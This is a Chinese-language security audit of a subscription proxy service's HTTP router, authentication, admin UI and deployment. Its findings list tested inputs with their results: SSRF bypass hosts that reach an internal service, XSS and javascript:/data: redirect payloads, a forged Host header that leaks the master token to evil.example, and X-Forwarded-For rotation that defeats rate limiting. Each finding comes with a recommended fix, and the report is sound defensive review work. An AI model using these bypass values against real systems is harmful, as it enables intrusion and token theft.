# r5 审查：HTTP 服务 / 鉴权 / 安全 / 前端 UI

范围：`src/server/router.ts`、`src/server/ui.ts`、`src/worker.ts`、`src/dev-server.ts`、`api/index.ts`、`wrangler.toml`、`docker-compose.yml`
方式：只读源码 + 直接调用 `handleRequest()` 实测（未起服务、未联网、未改动任何源码）。
基线：本轮已修项的复核结论 = 通过（`/raw` 鉴权、`ADMIN_TOKEN` 默认拒绝、`cache-control`、`esc()`、`mask=proxy` 基础校验），下列条目均为**存量残留**问题。

---

## 鉴权 / 安全

### P0-1 伪装 `proxy` 可绕过读到内网：`localhost.` 尾点与 IPv4-mapped IPv6
位置：`src/server/router.ts:531-556`（fetch 主体）、`:561-580`（`isPrivateHost`）
现象：`isPrivateHost` 纯字符串前缀判断，且假设 `URL.hostname` 与输入同形。实测两个变体直接穿过校验并真的回源到 127.0.0.1 服务：
```
http://127.0.0.1:8799        -> 502 bad target     （拦住）
http://2130706433:8799       -> 502 bad target     （URL 规范化成 127.0.0.1，顺手拦住）
http://0x7f000001:8799       -> 502 bad target
http://0177.0.0.1:8799       -> 502 bad target
http://localhost.:8799       -> 200 text/html | INTERNAL-SECRET id=42 ...   ← 绕过
http://[::ffff:7f00:1]:8799  -> 200 text/html | INTERNAL-SECRET id=42 ...   ← 绕过
http://[::ffff:127.0.0.1]:8799 -> 200（同上，hostname 被归一化成 [::ffff:7f00:1]）
```
根因：`new URL('http://[::ffff:127.0.0.1]/').hostname` 归一化为 `[::ffff:7f00:1]`，`:563` 剥掉 `::ffff:` 后剩 `7f00:1`，`:565-570` 的 IPv6 分支只判 `::1`/`::`/`fc**`/`fe8*`，其余一律 `false` → 放行。即 `:563` 的映射地址判定在 URL 场景下是死代码；十进制/十六进制/八进制反而被 WHATWG 规范化"顺手救了"。DNS 面零校验（`localhost.` 已是现成入口，`*.nip.io` 同理），因此 DNS 重绑定成立。
建议：按 IP 字面量判定（`node:net.isIP` + 手写 32/128 位段匹配），Worker 侧另加目标域名白名单；Node 侧给 `fetch` 传自定义 `lookup` 校验解析结果，堵住重绑定。

### P1-2 `proxy` 响应头全裸 + 透传 `text/html` → 同源脚本执行
位置：`:541-556`（只回填 `content-type`）
现象：伪装代理的响应只有 `content-type`，没有 `nosniff`/CSP/`cache-control`，且把上游 `text/html` 原样透传。
证据：`GET /x -> 200 {"content-type":"text/html"}`，body = `<script>alert(1)</script>`；`/big` → `502 too large`；`/cookie` → 上游 `set-cookie` 未透传（正确）。
风险链：这些 HTML/JS 与 `/admin`、`/api/*` **同源**，脚本里 `fetch('/api/settings')` 会带上 HttpOnly 的 `subkit_admin` cookie，`adminOk()` 直接通过 → 可读出/改写全部设置（含 token、mask 目标）。伪装对象被投毒或指向任意第三方站点时，等价于同源 stored XSS + 后台接管。
建议：proxy 响应统一加 `x-content-type-options: nosniff`、`cache-control: no-store`、`Content-Security-Policy: sandbox allow-scripts`；更稳的是把伪装做成固定静态壳，不代理任意第三方 HTML。

### P1-3 SUBAPI 转发把主 token 交给第三方，且内部 URL 用请求 Host 拼接
位置：`:357-398`（`raw` 拼接 `:370`、`fetch` `:384`）
现象：`raw = ${url.origin}/raw?token=<settings.token>`，而 `url` 的 origin 来自请求 `Host`（`api/index.ts:17`、`dev-server.ts:23` 都用 `req.headers.host` 拼 base）。SUBAPI 是第三方服务，等于把**主订阅 token** 明文发过去。
证据：
```
GET http://evil.example/tk?target=clash
-> converter 收到: /sub?target=clash&url=http://evil.example/raw?token=tk&insert=false...
-> 响应头 profile-web-page-url: http://evil.example
```
任意能发一次请求的人都能让服务端主动把 token 送到攻击者域名（前置条件：已配 SUBAPI）。
建议：内部 URL 用 `env.PUBLIC_ORIGIN` 或请求上下文里不可伪造的 origin，绝不取 `Host`；不把主 token 给转换器（改签短期一次性 token）；`profile-web-page-url` 走域名白名单。

### P1-4 订阅与裸链接响应缺 `no-store`，存在 CDN 缓存面
位置：`/raw` `:519-526`、`viaConverter` `:388-394`、错误响应 `:306/340/507/520`
现象：内置渲染已有 `cache-control: no-store`（本轮修复生效），但 `/raw` 与"外部转换"两条路径完全没有，`viaConverter` 还丢掉了 `nosniff` 和 `content-disposition`。
证据：
```
builtin   /tk?target=clash -> {"cache-control":"no-store","x-content-type-options":"nosniff",...}
converter /tk?target=clash -> {"content-type":..,"profile-update-interval":"12","profile-web-page-url":"http://x"}
/raw?token=tk              -> {"content-type":"text/plain; charset=utf-8"}     ← 无 no-store
```
`/raw` 的内容是全部节点的明文链接（最敏感），一旦被按 URL 缓存的 CDN/反代/SW 命中即持久化。
建议：抽 `subHeaders()` 统一注入 `no-store`/`nosniff`，错误响应（401/403/422/429/502）同样带 `no-store`；`/raw` 补 `content-disposition`。

### P1-5 限流：进程内 Map（多 isolate 失效）+ XFF 可伪造 + 计数可被重置，且 `/admin` 零限速
位置：`:402-419`（`hits`/`rateLimited`/`clientKey`）
实测：
```
同一 IP 连打 /tk                        -> 第 61 次起 429（逻辑本身正确）
每次换 X-Forwarded-For（90 次）          -> 全 422，无 429          ← 完全绕过
每次换 cf-connecting-ip（90 次）         -> 全 422，无 429
/admin?token=guessN 连打 120 次          -> 401×120，无 429        ← 登录口无限速
/api/configs 伪造 cookie 120 次          -> 401×120，无 429
9.9.9.9 打满 429 → 轮换 5100 个 IP 触发 hits.clear() → 9.9.9.9 恢复 59 次非 429
```
- Workers：`hits` 是模块级 Map，每个 isolate 一份；同一 colo 可起多 isolate、isolate 淘汰即归零，`60/min` 实际是"每 isolate 每 60s"，上限被乘性放大（CF 文档口径：内存状态不跨 isolate）。
- Node/Docker（`api/index.ts`、`dev-server.ts`）没有边缘写 `cf-connecting-ip`，于是退化到客户端可任意设置的 `x-forwarded-for` → 实测完全绕过。
- `:408` 的 `hits.size > 5000 → hits.clear()` 是攻击者可触发的**全局重置**（IP 轮换即可），连带清掉别人的计数，已实测复现。
- `/admin`、`/api/*` 完全没有限速：`ADMIN_TOKEN` 由部署者手填（常见 6–12 位），可无限穷举。
建议：Workers 用 Durable Object / Cloudflare Rate Limiting 规则；Node 侧只信 `cf-connecting-ip`/`x-real-ip`（并要求反代覆写）或直接用 socket 远端地址；`/admin` 失败计数按 IP + 全局双层 + 指数退避；`hits.clear()` 换成带 TTL 的 LRU。

### P1-6 鉴权矩阵：token 走 URL、cookie 即主密钥、保留路径冲突、畸形 cookie 打 500
位置：`adminOk` `:430-435`、`cookieOf` `:421-428`、`pathToken` `:502-515`、`/admin` `:455-472`
实测（`ADMIN_TOKEN=adm`、`settings.token=s3cret`、`guestToken=g1`；422 = 已过鉴权门）：
```
/admin 无 cookie              -> 401（登录页）        /admin?token=adm -> 200 + set-cookie
/admin?token=wrong            -> 401（不发 cookie）
/api/health 无 cookie         -> 401                  /api/settings?token=adm -> 200  ← token 走 URL 对全部 API 有效
/sub、/sub?token=bad          -> 401                  /sub?token=s3cret、?token=g1 -> 422
/raw?token=g1                 -> 200（访客 token 也能拿全部明文链接，与主 token 同权）
cookie 过期语义               -> 仅浏览器侧 Max-Age=604800，服务端无会话/无过期校验/无登出
subkit_admin=%E0%A4%A        -> 500 internal error   ← decodeURIComponent 抛错（:425 无 try）
token='admin' 时 /admin 订阅  -> 401（VIP URL 与保留路径冲突，实测）；token='a b' -> /a%20b 404（永不匹配）
未配 ADMIN_TOKEN              -> /admin 503、/api/* 401（已修，符合预期）
```
结论：矩阵本身"默认拒绝"是对的，但①`?token=` 在 `/api/*` 上也生效 → 主密钥进访问日志/CDN 日志/浏览器历史；②cookie 存 `ADMIN_TOKEN` 原文，一次泄露即永久有效，只有换 `ADMIN_TOKEN` 才能踢人；③`/<token>` 与 `/admin|/api|/raw|/sub` 无互斥，非 ASCII token 的路径形态静默失效；④畸形 cookie 让未认证者稳定制造 500 + `console.error` 噪音。
建议：`/api/*` 只收 cookie 或 `Authorization`，拒绝 `?token=`；cookie 存 `HMAC(ADMIN_TOKEN)` 派生值以支持失效/轮换，加 `__Host-` 前缀与固定 `Secure`；token 字符集约束为 `[a-z0-9]{8,}` 并禁保留名；路径比对前 `decodeURIComponent` 且包 try。

### P1-7 伪装 `redirect` 不校验目标：任意协议直落 `Location`
位置：`:530`（`Response.redirect(target, 302)`）
实测：
```
https://evil.example/p   -> 302 Location: https://evil.example/p
javascript:alert(1)      -> 302 Location: javascript:alert(1)    ← 未拦
data:text/html,x         -> 302 Location: data:text/html,x       ← 未拦
https://user:pw@evil/    -> 302 原样（凭证进 URL）
//evil.example           -> 500 {"ok":false,"message":"internal error"}
```
`Response.redirect` 在 Node(undici) 下不校验 scheme，`javascript:`/`data:` 原样落盘；畸形值抛错变 500。任何未命中路径都会跳转 → 域名直接成了开放重定向/钓鱼中转，对"伪装"用途尤其致命（易被浏览器/反诈标记）。
建议：与 `proxy` 共用 `sanitizeTarget()`，`redirect` 只接受 `https:` + 白名单域名，非法值回落到 nginx 页；错误目标返回 400 而非 500。

## 输入校验 / 错误边界 / 前端

### P2-8 非 JSON body 打 500、类型错静默清空、脏 sources 打挂订阅、无体积上限
位置：`handleConfigs` `:104`、`/api/settings` `:488`、`/api/sources` `:496-497`
实测：
```
PUT /api/settings body='<html>'                  -> 500 internal error（应 400）
POST /api/configs body='nope'                    -> 500 internal error
PUT /api/sources body={"sources":"a\nb"}         -> 200 {"items":[]}        ← 类型不对就静默清空全部节点源
PUT /api/sources body={"sources":[1,{"a":1}]}    -> 200 存入 → 之后 /sub 抛 TypeError → 500
POST /api/configs content 3MB                    -> 200（无上限；CF KV 单值上限 25MB）
PUT /api/configs/<不存在id>                      -> 200 且新建了另一个 id（静默分叉，应 404）
```
`parseText()` 收到非字符串直接 `text.split is not a function`（栈：`collectNodes → parseText → serveSubscription`），一次脏写把整条订阅打挂。
建议：所有 `request.json()` 包 try → 400；`sources` 校验 `Array.isArray && every(string)`，非法回 400 而非清空；`collectNodes` 对每个 src 做 `typeof` 断言；config ≤1MB、sources ≤512KB；PUT 不存在的 id 回 404。

### P2-9 KV 脏数据无防御：一条坏 config 打挂配置列表与订阅
位置：`src/store/configs.ts:48`（`getConfig`）、`:56`（`listConfigs`）无 try
实测：
```
kv.put('config:bad','not-json')
GET /api/configs     -> 500 internal error      （listConfigs 抛）
GET /api/configs/bad -> 500 internal error      （getConfig 抛）
kv.put('settings','<<corrupt>>')
GET /api/settings    -> 200 {enabled:false,token:""}   ← settings 有兜底，正确
/sub                 -> 403（enabled 丢失视为关站，可接受）
```
`settings`/`sources` 都有 try 兜底，唯独 config 没有：迁移写一半、手工改 KV、跨版本字段变化都会让管理台列表 + `pickConfigByCore` 一起 500。
建议：`getConfig` 包 try → `null`；`listConfigs` 跳过坏项并在响应里带 `broken:[id]`；`saveConfig` 前做结构校验（`core` 枚举、`content` 与 core 匹配）。

### P2-10 前端 XSS：3 处属性/时间未转义（当前不可控，属防御缺口）
位置：`src/server/ui.ts:444`（`c.updatedAt`）、`:445`（`data-edit`/`data-del` 的 `c.id`）
已核对结论：`esc()`（`:292`）确实覆盖了 `configOptions()` 的 `id`/`name`/`version`（`:338-339`）与表格的 `name`/`core`/`version`（`:441-443`）；预览用 `pre.textContent`（`:310`）、链接用 `textContent`（`:317-319`）、`state` 是常量 innerHTML（`:321`）——这些点安全。缺口是 `c.id` 拼进 `data-edit="..."`/`data-del="..."` 与 `c.updatedAt` 拼进 `<td>` 未 `esc`；当前 `id=newId()`（字母表 `a-z0-9`）、`updatedAt=new Date().toISOString()` 均不可控，故**目前不可利用**，但 `saveConfig` 直接信任 KV 历史记录，一旦旧数据/手工改 KV/将来允许自定义 id 就变 stored XSS，而 admin 页没有 CSP 兜底。
建议：`c.id`、`c.updatedAt` 一并 `esc()`；属性值用 `encodeURIComponent` 后解码；补 CSP（见 P2-11）。

### P2-11 响应头：admin 页缺 CSP、登录页/错误响应缺 `no-store`、nginx 页插值未转义
位置：`/admin` `:460-470`、`loginPage` `:437-446`、`maskPage` `:582-590`
现状（实测）：admin 页已带 `cache-control:no-store`、`x-frame-options:DENY`、`nosniff`、`referrer-policy:no-referrer`；https 下 `set-cookie` 带 `Secure`（`https://x/admin?token=adm` → `...; Secure`）——本轮修复验收通过。残留：
1. **无 CSP**：页面是内联 `<script>`（`ui.ts:289`）与内联样式，P2-10/P1-2 任一注入点都没有第二道闸。建议 `default-src 'none'; connect-src 'self'; img-src 'self' data:; style-src 'unsafe-inline'; script-src 'sha256-…'`。
2. `loginPage()` 的 401 只有 `content-type`，无 `no-store`/`nosniff`/`X-Frame-Options`（可被 iframe 嵌套做点击劫持式诱导输入 token）。
3. 错误响应（401/403/422/429/502）与 `mask=nginx` 页面都没有 `no-store`：429/422 可能被 CDN 缓存成"永久失败"。
4. `maskPage()` 把 `env.SUB_NAME` 直插 `<em>`（`:589`）未转义，与 `esc()` 同源的零成本修。
5. 无 `Strict-Transport-Security`、无 `Permissions-Policy`。
建议：抽 `securityHeaders(kind)` 统一注入三种页面（admin/login/mask）；把 `esc()` 提到共享模块复用。

### P3-12 部署面：serverless 兜底 MemoryKV 丢数据、生产容器跑 dev 服务器、compose 无 ADMIN_TOKEN、健康检查在鉴权之后
位置：`api/index.ts:7,10-15,17`、`src/dev-server.ts:32`、`docker-compose.yml`、`Dockerfile`、`src/worker.ts:4`、router `:473,477`
- `api/index.ts` 未配 `UPSTASH_*` 时退到模块级 `new MemoryKV()`：serverless 每个冷启动配置清零、多实例各自分叉（同一订阅在 A 实例 200、B 实例 403）。应强制要求 Upstash，否则启动即报错。
- `api/index.ts:17` 用 `x-forwarded-proto`+`Host` 拼 URL（见 P1-3），body 全量 `Buffer.concat` 无上限。
- `dev-server.ts:32` `server.listen(port)` 未指定 host → 绑 `0.0.0.0`，开发机管理台对同网段可见。
- `docker-compose.yml` 没有 `ADMIN_TOKEN` → 每次重启随机生成并打印，`restart: unless-stopped` 后进后台只能翻日志；无 healthcheck、无 `read_only`/`user`；`Dockerfile` 以 root 跑 `node src/dev-server.ts`，即**生产容器跑的是开发服务器**（并在日志里输出 token）。
- `/api/health` 在鉴权之后（实测无 cookie → 401），且不校验方法（实测 `PUT /api/health` → 200），探活/监控接不上。
- `worker.ts:4` 把绑定写成 `SUBKIT_KV: never`，靠 `never` 是 bottom type 才通过类型检查，等于放弃这层保护。
- mask 开启时未匹配的 `/api/*` 被伪装分支吞掉（实测 `GET /api/build`、`POST /api/settings` → 302），客户端拿不到 405 语义。
建议：`/api/health` 前移到鉴权之前并支持 HEAD；未匹配 API 方法在 mask 分支之前统一 405；compose 显式传 `ADMIN_TOKEN` + healthcheck；`listen(port, process.env.HOST ?? '127.0.0.1')`；修 `worker.ts` 类型。

---

## 整体评价

本轮已修项（默认拒绝、`/raw` 鉴权、`esc()`、`no-store`、proxy 五件套校验）经实测**确已生效**，鉴权矩阵的"默认拒绝 + 双 token"骨架方向正确，剩下的问题基本集中在"边界写成了字符串判断"这一处思维惯性上——`isPrivateHost`、`sanitizeTarget`、`resolveToken` 三处都只防住了字面量形态，一旦输入经过 URL 规范化或域名解析就全部失效，而这三处恰好是唯一的外网攻击面。
最该先修的是 P0-1 与 P1-2：伪装功能当前既能把内网读出来，又能把第三方 HTML 以同源身份塞回浏览器，两者叠加后一次配置就把管理台交出去了；其次是 P1-5/P1-6，限速在 Node 部署下形同虚设、`/admin` 完全裸奔、cookie 就是主密钥原文，这三点让"默认拒绝"的收益被大幅抵消。
前端与响应头已接近及格线，剩余都是零成本的防御性加固（3 处 `esc`、一份 CSP、一个 `subHeaders()`），建议随上面两批一起进；工程面（P3-12）属于"能跑但别照此上线"的部署债，至少先让生产容器别再跑 dev 服务器。

